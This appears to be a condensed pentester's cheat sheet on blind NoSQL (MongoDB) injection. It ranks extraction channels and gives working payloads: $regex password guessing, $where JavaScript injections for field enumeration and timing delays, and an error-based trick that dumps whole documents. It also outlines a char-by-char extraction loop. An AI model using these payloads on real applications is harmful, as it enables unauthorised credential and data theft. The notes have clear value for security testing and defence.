# Blind detection and data extraction

Distilled from notes 01, 06, 08, 09, 10, 14, 16. Paraphrased. Pick the fastest channel the target gives you.

## Channel priority (fastest first)
1. **Reflected result** - the query result or an error with data appears directly. Rare but easiest.
2. **Error-based** - the app leaks DB errors: `throw new Error(JSON.stringify(this))` (or `$expr:{$toInt:[...]}`) dumps whole documents incl. unknown field names in ONE shot per doc. Fastest blind channel (note 16).
3. **Boolean-based** - response differs for true vs false conditions; extract char-by-char.
4. **Time-based** - only when nothing else differs; slowest.

## Boolean-based extraction (operator)
Known-true vs known-false to establish the oracle, then $regex per char:
```
{"username":"admin","password":{"$regex":"^a"}}  ... ^b ... ^ab ... ^abc
```
Or via $where boolean: `admin' && this.password[0] == 'a' || 'a'=='b`.
Differential to watch: response body, content-length, status code, a redirect (302 = valid), presence of a logged-in marker.

## Field-name enumeration (unknown schema)
MongoDB is schemaless - find fields before extracting.
- JS: `{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}` (1st char of 1st field name); iterate `[index]` and `^.{n}c.*`.
- Dictionary: `admin' && this.password!=''` vs `admin' && this.foo!=''` (existing field matches the known-field response).
- Error-based (note 16) sidesteps this entirely - the dumped document shows every field name.

## Boolean/time automation (shape of the script)
Per char position, per candidate (`a-z A-Z 0-9` + symbols), send the extend-by-one-char payload and test the differential; on match, keep the char and advance. Example payload set (bracket form):
```
password[$regex]=^{known}{candidate}.*     # 302/true-marker -> candidate confirmed
```
Prefer a stable differential (status code or a unique body token). Discard the first request (new-IP noise). Known tools: NoSQLMap (`-t` boolean/error/time, `--sql-shell`), NoSQL-Exploitation-Framework, or a short Python loop.

## Timing-based (last resort)
Baseline the load time first. `{"$where":"sleep(5000)"}` or the CPU busy-loop (more portable). Conditional delay per char. Slow and noisy; use when no content/error/boolean difference exists.

## What you can actually reach
NoSQLi extraction is usually limited to the collection the query runs against (e.g. all blog comments, not user passwords) unless `$lookup`/aggregate or a `$where` across collections is available - unlike SQLi which can reach the whole DB. Scope the claim to what the injected query can read (notes 08, 11).
